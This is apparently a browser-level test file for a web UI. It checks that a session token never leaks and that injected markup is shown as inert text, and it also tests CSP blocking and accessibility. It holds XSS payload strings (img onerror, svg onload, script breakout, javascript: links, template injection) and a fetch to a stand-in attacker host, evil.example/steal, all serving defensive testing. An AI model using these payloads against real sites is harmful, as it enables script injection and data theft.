/* eslint-disable @typescript-eslint/no-explicit-any */
// M4.3a tester PASS 2, browser level (real headless Chromium, the production build, the fake API server of helpers.ts).
// Hostile strings in EVERY rendered field, token leaks everywhere (DOM, URL, storage, history, console, error screens), focus, contrast in both
// themes for every text colour pair, 360 px error screens, target size. Tests named FINDING-P2-n are RED ON PURPOSE: they pin a real UI bug.
// Set ATLAS_SHOTS=<folder> to also save screenshots of the screens (for a human to look at).
import { mkdirSync } from 'node:fs';
import { join } from 'node:path';
import { afterAll, beforeEach, describe, expect, it } from 'vitest';
import { newToken } from '../helpers.ts';
import { contrastOf, cleanBuild, consoleProblems, count, finding, findingsResponse, launchBrowser, makeFake, newUiPage, openPanel, openResultTab, closePanel, session, text, tid, until } from './helpers.ts';
import type { FakeApi } from './helpers.ts';
import { requestNote } from './request-note.ts';

const TOKEN = newToken();
let browser: any;
let fake: FakeApi;
let setup: Promise<void> | undefined;
beforeEach(async () => {
  setup ??= (async () => {
    ({ fake } = await makeFake(TOKEN));
    browser = await launchBrowser();
  })();
  await setup;
  fake.reset();
  fake.requests.length = 0;
}, 200_000);
afterAll(async () => {
  await browser?.close().catch(() => undefined);
  await fake?.stop();
  await cleanBuild();
});

const SHOTS = process.env['ATLAS_SHOTS'];
async function shot(page: any, name: string): Promise<void> {
  if (!SHOTS) return;
  mkdirSync(SHOTS, { recursive: true });
  await page.screenshot({ path: join(SHOTS, `${name}.png`) });
}
async function open(o: Parameters<typeof newUiPage>[1] = {}, hash = `#t=${TOKEN}`): Promise<{ page: any; context: any; log: any }> {
  const ui = await newUiPage(browser, o);
  await ui.page.goto(`${fake.origin}/${hash}`);
  return ui;
}
const ready = (page: any, n = 1): Promise<any> => until(async () => (await count(page, 'finding')) >= n, 'the findings show', 30_000);

// ------------------------------------------------------------------------------------------------ token leaks
describe('P2 rule 4: the token is nowhere it must not be', () => {
  it('P2-TOKEN after a full session (open, job, cancel, ignore, language, theme): not in the DOM, URL, title, referrer, history state, localStorage, performance entries, console or any request URL; sessionStorage holds it under ONE key; no request carries a Referer', async () => {
    const { page, context, log } = await open();
    try {
      await ready(page);
      await openPanel(page, 'work');
      await tid(page, 'job-analyze').click();
      await until(() => fake.count('POST', '/api/jobs') === 1, 'job posted');
      fake.job({ status: 'running', step: 'read' });
      await until(async () => (await text(page, 'job-progress')).length > 0, 'progress text');
      await tid(page, 'finding-ignore').first().click();
      await tid(page, 'lang-select').selectOption('en');
      await tid(page, 'theme-toggle').click();
      const snap = await page.evaluate(() => ({
        html: document.documentElement.outerHTML,
        href: location.href,
        hash: location.hash,
        title: document.title,
        referrer: document.referrer,
        state: JSON.stringify(history.state),
        local: JSON.stringify({ ...localStorage }),
        sessionKeys: Object.keys(sessionStorage),
        sessionVals: Object.values(sessionStorage),
        // the navigation entry keeps the URL the tab was OPENED with (the address the user pasted): that is the browser's own record, not ours
        perf: performance.getEntriesByType('resource').map((e) => e.name),
        text: document.body.innerText,
      }));
      expect(snap.html).not.toContain(TOKEN);
      expect(snap.text).not.toContain(TOKEN);
      expect(snap.href).not.toContain(TOKEN);
      expect(snap.hash, 'the fragment is gone').toBe('');
      expect(snap.title + snap.referrer + snap.state).not.toContain(TOKEN);
      expect(snap.local, 'localStorage never holds the token').not.toContain(TOKEN);
      expect(snap.sessionKeys.length, 'sessionStorage: one key').toBe(1);
      expect(snap.sessionVals).toEqual([TOKEN]);
      expect(snap.perf.join('\n')).not.toContain(TOKEN);
      expect(JSON.stringify(log.console)).not.toContain(TOKEN);
      expect(JSON.stringify(log.pageErrors)).not.toContain(TOKEN);
      for (const r of log.requests) expect(r.url()).not.toContain(TOKEN);
      for (const h of await log.headers()) {
        expect(h.headers['referer'], `${h.method} ${h.url}`).toBeUndefined();
        if (h.url.includes('/api/')) expect(h.headers['authorization']).toBe(`Bearer ${TOKEN}`);
        else expect(h.headers['authorization'], `no token on a static request ${h.url}`).toBeUndefined();
      }
      // Back must not bring the fragment back
      await page.goBack().catch(() => undefined);
      expect(page.url()).not.toContain(TOKEN);
    } finally {
      await context.close();
    }
  });

  it('P2-TOKEN the token lives in the TAB: a second tab of the same browser context has none (no-token screen, zero API calls); a reload of the first tab still works', async () => {
    const { page, context } = await open();
    try {
      await ready(page);
      const before = fake.requests.length;
      const other = await context.newPage();
      await other.goto(`${fake.origin}/`);
      await until(async () => (await other.getByTestId('screen-no-token').count()) === 1, 'no-token screen in the second tab');
      // u18 (backlog u16, one 6-vs-5 failure with an unknown cause): name what came in, never the token itself
      const came = requestNote(fake.requests.slice(before), fake.token);
      expect(fake.requests.length, `the second tab asked nothing; new requests: ${JSON.stringify(came)}`).toBe(before);
      await page.reload();
      await ready(page);
    } finally {
      await context.close();
    }
  });

  it('P2-TOKEN the error screens (no token, session ended, malformed fragment) show no token and no part of one, and their screenshots are saved when ATLAS_SHOTS is set', async () => {
    const a = await open({}, '');
    await until(async () => (await a.page.getByTestId('screen-no-token').count()) === 1, 'no-token');
    await shot(a.page, 'p2-no-token');
    expect(await a.page.content()).not.toContain(TOKEN);
    await a.context.close();

    const bad = await open({}, `#t=${TOKEN.slice(0, 20)}`);
    await until(async () => (await bad.page.getByTestId('screen-no-token').count()) === 1, 'no-token (short)');
    expect(await bad.page.content(), 'a partial token is not echoed').not.toContain(TOKEN.slice(0, 20));
    expect(await bad.page.evaluate(() => location.hash)).toBe('');
    await bad.context.close();

    const e = await open({}, `#t=${newToken()}`); // a wrong (old) token: every call is 401
    await until(async () => (await e.page.getByTestId('screen-ended').count()) === 1, 'ended screen');
    await shot(e.page, 'p2-ended');
    expect(await e.page.content()).not.toContain(TOKEN);
    expect(await e.page.evaluate(() => JSON.stringify({ ...sessionStorage, ...localStorage }))).toBe('{}');
    await e.context.close();
  });
});

// ------------------------------------------------------------------------------------------------ hostile strings in every field
const H = {
  img: '<img src=x onerror="window.__pwned=1">',
  script: '</script><script>window.__pwned=1</script>',
  js: 'javascript:window.__pwned=1',
  svg: '"><svg onload=window.__pwned=1>',
  tmpl: '{{constructor.constructor("window.__pwned=1")()}}',
  dollar: "$& $1 $` $' {0} {1} %s %d",
};
describe('P2 rule 5: hostile text in EVERY field (nothing injected, nothing run, text verbatim)', () => {
  it('P2-HOSTILE node title, flow name, evidence ref (also as `constructor`, `toString`, `hasOwnProperty`), diagnostics of graph AND findings (code, args, file), SSE step, job error args, project name, ignore error args', async () => {
    const f1 = finding(1, { nodeId: 'constructor', evidence: [{ kind: 'graph', ref: 'constructor' }, { kind: 'graph', ref: 'toString' }, { kind: 'recording', ref: 'hasOwnProperty' }, { kind: 'graph', ref: H.img }] });
    const f2 = finding(2, { message: { code: 'rule.noJson204', args: [H.dollar, `${H.js}:1`] } });
    const body: any = findingsResponse([f1, f2], { diagnostics: [{ code: H.script, severity: 'error', file: H.img, line: 7, args: [H.svg, 3] }] });
    body.nodes[f2.nodeId] = { title: H.tmpl, kind: 'client', file: H.js };
    body.flows[f2.flowId] = { name: H.svg };
    f2.evidence = [{ kind: 'recording', ref: f2.flowId }, { kind: 'graph', ref: f2.nodeId }];
    body.findings[1].evidence = f2.evidence;
    delete body.nodes['constructor']; // findingsResponse() adds a node for every nodeId: this finding's node is NOT in the answer
    fake.replies['GET /api/findings'] = { status: 200, body };
    const graph: any = (await import('./helpers.ts')).goldenGraphResponse();
    graph.diagnostics = [{ code: H.img, severity: 'warn', file: H.js, args: [H.script, H.dollar] }];
    fake.replies['GET /api/graph'] = { status: 200, body: graph };
    fake.replies['GET /api/session'] = { status: 200, body: session({ project: { name: H.svg.slice(0, 60) } }) };
    fake.replies['POST /api/ignore'] = { status: 409, body: { error: { code: 'ignore.unreadable', args: [H.img, 5] } } };
    const { page, context, log } = await open({ locale: 'en-US' });
    try {
      await ready(page, 2);
      await page.locator('[data-testid=notes-box] summary').click();
      fake.replies['GET /api/jobs/j-new'] = { status: 200, body: { apiVersion: 1, id: 'j-new', kind: 'test', status: 'failed', step: 'tests', startedAt: 1, endedAt: 2, error: { code: 'app.startFailed', args: [H.img, H.script, 4] }, diagnostics: [] } };
      fake.job({ kind: 'test', status: 'running', step: H.img.slice(0, 32) });
      await until(async () => (await text(page, 'job-progress')).includes(H.img.slice(0, 20)), 'the hostile step is shown as text');
      fake.job({ kind: 'test', status: 'failed', step: 'tests' });
      await until(async () => (await count(page, 'job-error')) > 0, 'job error');
      await tid(page, 'finding-ignore').first().click();
      await until(async () => (await count(page, 'toast')) > 0, 'ignore error toast');
      await shot(page, 'p2-hostile');
      const all: string = await page.locator('body').innerText();
      // text, verbatim (the node title / flow name / diagnostic file / ignore args)
      for (const s of [H.tmpl, H.svg, H.js, H.img, 'constructor', 'toString', 'hasOwnProperty']) expect(all, s).toContain(s);
      // `constructor` as a node id must not become the node's title ("undefined")
      expect(all).not.toContain('undefined');
      expect(all).not.toContain('[object');
      expect(all).not.toContain('function');
      const where: string = await tid(page, 'finding-where').first().innerText();
      expect(where, 'a node id that is an Object.prototype name is not a node').toBe('client/src/f1.js:1');
      expect(await page.evaluate(() => (window as any).__pwned)).toBeUndefined();
      expect(await page.locator('#root img, #root svg[onload], #root [onerror], #root [onload], #root iframe, #root object, #root embed, #root form, #root a, #root script, #root style').count(), 'nothing but our own markup').toBe(0);
      expect(await page.evaluate(() => [...document.querySelectorAll('*')].filter((e) => [...e.attributes].some((a) => /^on/i.test(a.name))).length)).toBe(0);
      expect(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth)).toBeLessThanOrEqual(0);
      expect(log.dialogs).toEqual([]);
      expect(log.pageErrors).toEqual([]);
      expect(consoleProblems(log, ['409 /api/ignore', '404 /api/recording', '404 /api/tests'])).toEqual([]);
    } finally {
      await context.close();
    }
  });

  it('P2-HOSTILE `__proto__`, `constructor`, `hasOwnProperty` as an error code, a diagnostic code and a finding message code are shown as the code (text); the page keeps working', async () => {
    const f = finding(1, { message: { code: '__proto__', args: ['a'] } });
    fake.replies['GET /api/findings'] = { status: 200, body: findingsResponse([f], { diagnostics: [{ code: 'constructor', severity: 'info', args: [] }] }) };
    fake.replies['POST /api/jobs'] = { status: 409, body: { error: { code: 'hasOwnProperty', args: [] } } };
    const { page, context, log } = await open();
    try {
      await ready(page);
      expect(await text(page, 'finding-title')).toBe('__proto__');
      await openPanel(page, 'work');
      await tid(page, 'job-analyze').click();
      await until(async () => (await count(page, 'toast')) > 0, 'toast');
      expect(await text(page, 'toast')).toContain('hasOwnProperty');
      expect(log.pageErrors).toEqual([]);
      expect(consoleProblems(log, ['409 /api/jobs'])).toEqual([]);
    } finally {
      await context.close();
    }
  });
});


// ------------------------------------------------------------------------------------------------ structure (mutants U9, U10, U11)
describe('P2 structure: what the screens must keep (mutants U9, U10, U11)', () => {
  it('P2-STRUCT an error box is an alert (assistive tech hears it); duplicate finding ids still render one row each; a diagnostic of the GRAPH answer (not only of findings) is in the notes box', async () => {
    fake.replies['GET /api/findings'] = { status: 200, body: findingsResponse([finding(1), finding(1)], { diagnostics: [{ code: 'findings.note', severity: 'info', file: 'from-findings.js', args: [] }] }) };
    const graph: any = (await import('./helpers.ts')).goldenGraphResponse();
    graph.diagnostics = [{ code: 'graph.note', severity: 'warn', file: 'from-graph-answer.js', args: [] }];
    fake.replies['GET /api/graph'] = { status: 200, body: graph };
    const a = await open();
    try {
      await ready(a.page, 2);
      expect(await count(a.page, 'finding'), 'two findings with the same id are two rows').toBe(2);
      await a.page.locator('[data-testid=notes-box] summary').click();
      const notes: string = await text(a.page, 'notes-box');
      expect(notes).toContain('from-graph-answer.js');
      expect(notes).toContain('from-findings.js');
    } finally {
      await a.context.close();
    }
    fake.replies['GET /api/graph'] = { status: 422, body: { error: { code: 'stack.unsupported', args: ['x'] } } };
    const b = await open();
    try {
      await until(async () => (await count(b.page, 'error-box')) > 0, 'the analysis error box');
      expect(await tid(b.page, 'error-box').first().getAttribute('role')).toBe('alert');
      await shot(b.page, 'p2-error-box');
    } finally {
      await b.context.close();
    }
  });
});


// ------------------------------------------------------------------------------------------------ the second wall
describe('P2 rule 2: the CSP is a second wall (obfuscated forms of innerHTML / eval pass the lint and the greps: see 03-tests.md, mutants A2-A6)', () => {
  it('P2-CSP even if markup or script got into the page, nothing runs and nothing leaves the origin: inline handler, javascript: link, inline <script>, srcdoc iframe, inline style, <base>, form post, fetch / image / stylesheet to another origin, string code in a timer', async () => {
    const { page, context, log } = await open();
    try {
      await ready(page);
      const out: Record<string, unknown> = await page.evaluate(async () => {
        const w = window as any;
        w.__v = [] as string[];
        document.addEventListener('securitypolicyviolation', (e) => w.__v.push(e.effectiveDirective));
        const wait = (ms: number): Promise<void> => new Promise((ok) => setTimeout(ok, ms));
        const host = document.createElement('div');
        document.body.appendChild(host);
        // 1 an inline handler, 2 a javascript: link, 3 an inline script, 4 a srcdoc iframe, 5 an inline style attribute, 6 a <base>, 7 a form to another origin, 8 a stylesheet link, 9 an image
        host.innerHTML =
          '<img id="i1" src="x" onerror="window.__pwned=1">' +
          '<a id="a2" href="javascript:window.__pwned=2">x</a>' +
          '<iframe id="f4" srcdoc="<script>parent.__pwned=4</script>"></iframe>' +
          '<p id="p5" style="color: rgb(1, 2, 3)">s</p>' +
          '<form id="m7" action="https://evil.example/post" method="post"><button id="b7" type="submit">go</button></form>' +
          '<link rel="stylesheet" href="https://evil.example/x.css">' +
          '<img id="i9" src="https://evil.example/x.png">';
        const s3 = document.createElement('script');
        s3.textContent = 'window.__pwned=3';
        host.appendChild(s3);
        const b6 = document.createElement('base');
        b6.href = 'https://evil.example/';
        document.head.appendChild(b6);
        (document.getElementById('a2') as HTMLAnchorElement).click();
        (document.getElementById('b7') as HTMLButtonElement).click();
        // string code through a timer is the eval path that the page's CSP governs even when the caller is the devtools protocol
        (setTimeout as unknown as (s: string, ms: number) => void)('window.__pwned = 5', 0);
        let fetched = 'no-error';
        try {
          await fetch('https://evil.example/steal');
        } catch (e) {
          fetched = String((e as Error).name);
        }
        await wait(600);
        return {
          pwned: w.__pwned ?? null,
          violations: w.__v as string[],
          p5: getComputedStyle(document.getElementById('p5')!).color,
          baseHref: document.baseURI,
          fetched,
          url: location.href,
        };
      });
      expect(out['pwned'], 'no injected script ran').toBeNull();
      expect(out['fetched'], 'fetch to another origin fails').toBe('TypeError');
      expect(out['p5'], 'an inline style attribute does not apply').not.toBe('rgb(1, 2, 3)');
      expect(new URL(String(out['baseHref'])).origin, 'a <base> does not change the base').toBe(fake.origin);
      expect(String(out['url'])).not.toContain('evil.example');
      const dirs = new Set(out['violations'] as string[]);
      for (const need of ['connect-src', 'img-src', 'style-src-elem', 'style-src-attr', 'script-src-attr', 'script-src-elem', 'base-uri', 'form-action', 'script-src']) expect([...dirs].some((d) => d.startsWith(need.split('-')[0]!) && (d === need || d.startsWith(need))), `a ${need} violation was reported (got ${[...dirs].join(', ')})`).toBe(true);
      // the browser LOGS an attempt to another origin, but every one of them was blocked by the CSP before it left the machine
      const foreign = log.requests.filter((r: any) => new URL(r.url()).origin !== fake.origin);
      expect(foreign.length, 'the injected requests were attempted').toBeGreaterThan(0);
      for (const r of foreign) expect(String(r.failure()?.errorText), `${r.url()} was blocked by the CSP`).toMatch(/csp/i);
    } finally {
      await context.close();
    }
  });
});

// ------------------------------------------------------------------------------------------------ the real bugs (RED ON PURPOSE)
describe('P2 findings: real UI bugs, red on purpose (and one bidi pin)', () => {
  it('P2-BIDI a bidi override (U+202E) with NO closing mark inside a file name cannot spill out of its line: every text element of a finding is its own isolate (so the badges, the next line and the buttons keep their order). NOTE: inside the string itself the file name still shows reversed (finding P2-1, low, no test)', async () => {
    const f = finding(1, { file: 'client/src/\u202Egnp.js' }); // override, never closed
    fake.replies['GET /api/findings'] = { status: 200, body: findingsResponse([f]) };
    const { page, context } = await open();
    try {
      await ready(page);
      for (const id of ['finding-where', 'finding-title']) {
        const bidi: string = await tid(page, id).first().evaluate((e: Element) => getComputedStyle(e).unicodeBidi);
        expect(bidi, `${id} is an isolate`).toMatch(/isolate|plaintext/);
      }
      expect(await tid(page, 'finding-where').first().textContent()).toContain('\u202E');
      await shot(page, 'p2-bidi');
    } finally {
      await context.close();
    }
  });

  it('FINDING-P2-4 after "Bukan bug" the keyboard focus is not lost: the button that had focus disappears with its finding, so focus must move to a sensible place (not <body>)', async () => {
    fake.replies['GET /api/findings'] = { status: 200, body: findingsResponse([finding(1), finding(2)]) };
    fake.replies['POST /api/ignore'] = { status: 200, body: findingsResponse([finding(1, { ignored: true }), finding(2)]) };
    const { page, context } = await open();
    try {
      await ready(page, 2);
      await tid(page, 'finding-ignore').first().focus();
      await page.keyboard.press('Enter');
      await until(async () => (await count(page, 'finding-undo')) === 1, 'the finding moved to the ignored group');
      const active: string = await page.evaluate(() => (document.activeElement === document.body ? 'BODY' : (document.activeElement?.getAttribute('data-testid') ?? document.activeElement?.tagName ?? '?')));
      expect(active, 'focus after the action').not.toBe('BODY');
    } finally {
      await context.close();
    }
  });
});

// ------------------------------------------------------------------------------------------------ a11y: contrast of every text pair, target size, 360 px screens
describe('P2 a11y', () => {
  it('P2-A11Y every visible text colour passes 4.5:1 in BOTH themes: muted text, where-line, hints, reason, connection bar, alert, toast (error + calm), notes severity, empty state, buttons', async () => {
    fake.replies['GET /api/findings'] = {
      status: 200,
      body: findingsResponse([finding(1), finding(2, { ignored: true })], { diagnostics: [{ code: 'graph.partial', severity: 'warn', args: [] }, { code: 'x.err', severity: 'error', args: [] }] }),
    };
    fake.replies['GET /api/session'] = { status: 200, body: session({ trust: { granted: false } }) };
    fake.replies['POST /api/jobs'] = { status: 409, body: { error: { code: 'job.busy', args: [] } } };
    for (const scheme of ['light', 'dark'] as const) {
      const { page, context } = await open({ colorScheme: scheme });
      try {
        await ready(page);
        await page.locator('[data-testid=notes-box] summary').click();
        await page.locator('[data-testid=ignored-group] summary').click();
        await openPanel(page, 'work');
        await tid(page, 'job-analyze').click(); // a calm toast
        await until(async () => (await count(page, 'toast')) > 0, 'toast');
        await shot(page, `p2-${scheme}`);
        const sels = ['.top .word', '.proj', '.net', '.fhead .mu', '.fwhere', '.ftitle', '.fsec h3', '.fsec li', '.jobhint', '.reason', '.progress', '.group > summary', '.notes > summary', '.notes li', '.notes .sev', '.toast .msg', '.btn.pri', '.btn.sm', '.panel h2', '.fhead h2'];
        const bad: string[] = [];
        for (const sel of sels) {
          const els = page.locator(sel);
          for (let i = 0; i < Math.min(await els.count(), 3); i++) {
            const el = els.nth(i);
            if (!(await el.isVisible())) continue;
            const ratio = await contrastOf(el, `${scheme} ${sel}#${i}`);
            if (!(ratio >= 4.5)) bad.push(`${scheme} ${sel}#${i}: ${ratio.toFixed(2)}`);
          }
        }
        expect(bad, 'text below 4.5:1').toEqual([]);
      } finally {
        await context.close();
      }
    }
  });

  it('P2-A11Y every button is at least 24x24 CSS px (WCAG 2.2 target size) at 360 px, and no screen scrolls sideways: main, no-token, ended, error box, toast, notes open', async () => {
    fake.replies['GET /api/findings'] = { status: 200, body: findingsResponse([finding(1, { file: `client/src/${'very-long-directory-name-'.repeat(8)}f.js` })], { diagnostics: [{ code: 'graph.partial', severity: 'warn', file: 'a'.repeat(300), args: [] }] }) };
    fake.replies['GET /api/graph'] = { status: 422, body: { error: { code: 'stack.unsupported', args: ['x'.repeat(200)] } } };
    fake.replies['POST /api/jobs'] = { status: 403, body: { error: { code: 'trust.required', args: [] } } };
    const { page, context } = await open({ viewport: { width: 360, height: 740 } });
    try {
      await ready(page);
      // R3-5: the measurements of the old test run for EACH panel while it is on screen (the Findings / Notes controls in Results, the job buttons and the toast in Work)
      const measure = async (what: string): Promise<void> => {
        const small: string[] = await page.evaluate(() => [...document.querySelectorAll('button, select, summary')].filter((b) => { const r = b.getBoundingClientRect(); return r.width > 0 && (r.width < 24 || r.height < 24); }).map((b) => `${b.tagName}[${b.getAttribute('data-testid') ?? ''}]`));
        expect(small, `${what}: targets smaller than 24x24`).toEqual([]);
        expect(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth), `${what}: no sideways scroll`).toBeLessThanOrEqual(0);
        expect(await page.evaluate(() => [...document.querySelectorAll('*')].filter((e) => e.getBoundingClientRect().right > innerWidth + 1 && getComputedStyle(e).position !== 'fixed' && !e.closest('summary')).length), `${what}: nothing pokes out of the right edge`).toBe(0);
      };
      await openResultTab(page, 'findings');
      await page.locator('[data-testid=notes-box] summary').click();
      expect(await page.locator('[data-testid=finding-fix], [data-testid=notes-box] summary, [data-testid=finding-ignore]').count(), 'precondition: the Findings / Notes controls are on screen').toBeGreaterThan(0);
      await measure('Results panel (Findings + Notes open)');
      await closePanel(page, 'result'); // 360 px: a panel covers the whole map and hides the other edge tab
      await openPanel(page, 'work');
      await tid(page, 'job-analyze').click();
      await until(async () => (await count(page, 'toast')) > 0, 'toast');
      await shot(page, 'p2-360-main');
      expect(await tid(page, 'job-analyze').isVisible(), 'precondition: the job buttons are on screen').toBe(true);
      await measure('Work panel (job buttons + toast)');
    } finally {
      await context.close();
    }
    for (const [hash, id] of [['', 'screen-no-token'], [`#t=${newToken()}`, 'screen-ended']] as const) {
      const ui = await open({ viewport: { width: 360, height: 740 } }, hash);
      try {
        await until(async () => (await ui.page.getByTestId(id).count()) === 1, id);
        await shot(ui.page, `p2-360-${id}`);
        expect(await ui.page.evaluate(() => document.documentElement.scrollWidth - innerWidth)).toBeLessThanOrEqual(0);
      } finally {
        await ui.context.close();
      }
    }
  });

  it('P2-A11Y fonts are real and same-origin: Red Hat Text, Display and Mono loaded from woff2 files of this origin (no system fallback needed offline)', async () => {
    const { page, context, log } = await open();
    try {
      await ready(page);
      const ok: boolean[] = await page.evaluate(async () => { await document.fonts.ready; return ['14px "Red Hat Text"', '600 16px "Red Hat Display"', '13px "Red Hat Mono"'].map((f) => document.fonts.check(f)); });
      expect(ok).toEqual([true, true, true]);
      const fontReqs = log.requests.map((r: any) => r.url()).filter((u: string) => u.endsWith('.woff2'));
      expect(fontReqs.length).toBeGreaterThan(0);
      for (const u of fontReqs) expect(u.startsWith(fake.origin)).toBe(true);
    } finally {
      await context.close();
    }
  });
});
